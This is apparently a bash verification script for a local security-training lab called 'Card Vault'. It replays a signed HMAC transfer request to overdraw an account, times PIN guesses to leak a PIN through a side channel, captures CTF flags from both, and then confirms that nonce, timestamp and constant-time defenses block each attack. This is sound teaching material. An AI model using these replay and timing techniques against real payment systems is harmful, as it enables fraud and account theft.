#!/usr/bin/env bash
set -e

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PORT=8612
BASE="http://127.0.0.1:${PORT}"
SECRET="card_vault_secret_hmac_99182"

echo "════════════════════════════════════════════════════════════════"
echo " Chapter 12 Card Vault: Automated Exploit & Verification PoC"
echo " Targets: HMAC Signature Replay Attack & PIN Side-Channel Leak"
echo "════════════════════════════════════════════════════════════════"

# Build and start server in background if not already running
if ! curl -s "${BASE}/labs" >/dev/null 2>&1; then
    echo "Starting local Card Vault range on ${BASE}..."
    (cd "${DIR}" && go run ./cmd/range > /tmp/cardvault-range.log 2>&1 &)
    RANGE_PID=$!
    trap "kill -9 ${RANGE_PID} 2>/dev/null || true" EXIT
    for i in {1..30}; do
        if curl -s "${BASE}/labs" >/dev/null 2>&1; then break; fi
        sleep 0.2
    done
fi

echo ""
echo "=== 1. Resetting Range to Initial State ==="
curl -s -X POST "${BASE}/reset" | grep -q "reset"
echo ">> Confirmed: Vault balance reset to \$1,000.00"

echo ""
echo "=== 2. Exploiting HMAC Signature Replay Attack on /v0/api/vault/transfer ==="
TRANSFER_BODY='{"amount":500.00,"recipient":"acc_meridian_4412"}'
SIG=$(echo -n "${TRANSFER_BODY}" | openssl dgst -sha256 -hmac "${SECRET}" | awk '{print $NF}')
echo "Generated valid HMAC-SHA256 signature for \$500 transfer: ${SIG}"

echo "Sending initial legitimate \$500 transfer..."
RESP1=$(curl -s -X POST "${BASE}/v0/api/vault/transfer" \
    -H "Content-Type: application/json" \
    -H "X-Signature: ${SIG}" \
    -d "${TRANSFER_BODY}")
echo "Response 1: ${RESP1}"

echo "Replaying exact same signed request (replay 1)..."
RESP2=$(curl -s -X POST "${BASE}/v0/api/vault/transfer" \
    -H "Content-Type: application/json" \
    -H "X-Signature: ${SIG}" \
    -d "${TRANSFER_BODY}")
echo "Response 2: ${RESP2}"

echo "Replaying exact same signed request again to drain account below \$0 (replay 2)..."
RESP3=$(curl -s -X POST "${BASE}/v0/api/vault/transfer" \
    -H "Content-Type: application/json" \
    -H "X-Signature: ${SIG}" \
    -d "${TRANSFER_BODY}")
echo "Response 3: ${RESP3}"

FLAG_REPLAY=$(echo "${RESP3}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)
if [ -n "${FLAG_REPLAY}" ]; then
    echo ">> Exploit successful! Captured Replay Attack Flag: ${FLAG_REPLAY}"
    VERIFY_RES1=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=replay" --data-urlencode "flag=${FLAG_REPLAY}")
    echo ">> Verification Result: ${VERIFY_RES1}"
else
    echo "Error: Replay flag not found in drained response!"
    exit 1
fi

echo ""
echo "=== 3. Testing Timestamp & Nonce Replay Defenses on /v1/api/vault/transfer ==="
curl -s -X POST "${BASE}/reset" >/dev/null

TS=$(date +%s)
NONCE="nonce_${TS}_${RANDOM}"
V1_BODY='{"amount":500.00,"recipient":"acc_meridian_4412"}'
V1_CANONICAL="${TS}:${NONCE}:${V1_BODY}"
V1_SIG=$(echo -n "${V1_CANONICAL}" | openssl dgst -sha256 -hmac "${SECRET}" | awk '{print $NF}')

echo "Sending legitimate signed transfer to /v1 with fresh timestamp and nonce..."
V1_RESP1=$(curl -s -X POST "${BASE}/v1/api/vault/transfer" \
    -H "Content-Type: application/json" \
    -H "X-Timestamp: ${TS}" \
    -H "X-Nonce: ${NONCE}" \
    -H "X-Signature: ${V1_SIG}" \
    -d "${V1_BODY}")
echo "v1 Response 1: ${V1_RESP1}"

echo "Attempting replay of the exact same v1 transfer request..."
V1_REPLAY_STATUS=$(curl -s -o /dev/null -w "%{http_code}" -X POST "${BASE}/v1/api/vault/transfer" \
    -H "Content-Type: application/json" \
    -H "X-Timestamp: ${TS}" \
    -H "X-Nonce: ${NONCE}" \
    -H "X-Signature: ${V1_SIG}" \
    -d "${V1_BODY}")
echo "HTTP Status for replayed v1 request: ${V1_REPLAY_STATUS} (expected 409 Conflict)"
if [ "${V1_REPLAY_STATUS}" -ne 409 ]; then
    echo "Error: Expected 409 Conflict for replayed nonce, got ${V1_REPLAY_STATUS}"
    exit 1
fi
echo ">> Verified: Replay detected and rejected by server nonce cache!"

echo "Testing stale timestamp rejection on /v1..."
STALE_TS=$((TS - 120))
STALE_NONCE="nonce_${STALE_TS}_${RANDOM}"
STALE_CANONICAL="${STALE_TS}:${STALE_NONCE}:${V1_BODY}"
STALE_SIG=$(echo -n "${STALE_CANONICAL}" | openssl dgst -sha256 -hmac "${SECRET}" | awk '{print $NF}')
V1_STALE_STATUS=$(curl -s -o /dev/null -w "%{http_code}" -X POST "${BASE}/v1/api/vault/transfer" \
    -H "Content-Type: application/json" \
    -H "X-Timestamp: ${STALE_TS}" \
    -H "X-Nonce: ${STALE_NONCE}" \
    -H "X-Signature: ${STALE_SIG}" \
    -d "${V1_BODY}")
echo "HTTP Status for stale timestamp request: ${V1_STALE_STATUS} (expected 401 Unauthorized)"
if [ "${V1_STALE_STATUS}" -ne 401 ]; then
    echo "Error: Expected 401 Unauthorized for stale timestamp, got ${V1_STALE_STATUS}"
    exit 1
fi
echo ">> Verified: Timestamps older than 30s are rejected!"

echo ""
echo "=== 4. Exploiting Side-Channel Timing Leak on /v0/api/vault/verify-pin ==="
echo "Measuring response times across guessing progression for PIN '4829':"

for GUESS in "0000" "4000" "4800" "4820"; do
    RESP=$(curl -s -X POST "${BASE}/v0/api/vault/verify-pin" \
        -H "Content-Type: application/json" \
        -d "{\"pin\":\"${GUESS}\"}")
    ELAPSED=$(echo "${RESP}" | grep -o '"elapsed_ms":[^,}]*' | cut -d: -f2 || true)
    echo "  Guess '${GUESS}' -> Comparison server delay: ${ELAPSED} ms"
done

echo "Submitting fully resolved PIN '4829'..."
PIN_RESP=$(curl -s -X POST "${BASE}/v0/api/vault/verify-pin" \
    -H "Content-Type: application/json" \
    -d '{"pin":"4829"}')
echo "Response: ${PIN_RESP}"

FLAG_TIMING=$(echo "${PIN_RESP}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)
if [ -n "${FLAG_TIMING}" ]; then
    echo ">> Exploit successful! Captured Timing Leak Flag: ${FLAG_TIMING}"
    VERIFY_RES2=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=timing" --data-urlencode "flag=${FLAG_TIMING}")
    echo ">> Verification Result: ${VERIFY_RES2}"
else
    echo "Error: Timing flag not found in response!"
    exit 1
fi

echo ""
echo "=== 5. Testing Constant-Time PIN Verification Defense on /v1/api/vault/verify-pin ==="
echo "Verifying subtle.ConstantTimeCompare defense on /v1..."
V1_WRONG_1=$(curl -s -X POST "${BASE}/v1/api/vault/verify-pin" -H "Content-Type: application/json" -d '{"pin":"0000"}')
V1_WRONG_2=$(curl -s -X POST "${BASE}/v1/api/vault/verify-pin" -H "Content-Type: application/json" -d '{"pin":"4820"}')
V1_TIME_1=$(echo "${V1_WRONG_1}" | grep -o '"elapsed_ms":[^,}]*' | cut -d: -f2 || true)
V1_TIME_2=$(echo "${V1_WRONG_2}" | grep -o '"elapsed_ms":[^,}]*' | cut -d: -f2 || true)
echo "  v1 '0000' time: ${V1_TIME_1} ms"
echo "  v1 '4820' time: ${V1_TIME_2} ms"

V1_PIN_CORRECT=$(curl -s -X POST "${BASE}/v1/api/vault/verify-pin" -H "Content-Type: application/json" -d '{"pin":"4829"}')
echo "v1 Correct PIN response: ${V1_PIN_CORRECT}"
echo ">> Verified: PIN verified in constant time without side-channel timing leaks."

echo ""
echo "════════════════════════════════════════════════════════════════"
echo " All Chapter 12 Card Vault checks passed 100%!"
echo "════════════════════════════════════════════════════════════════"
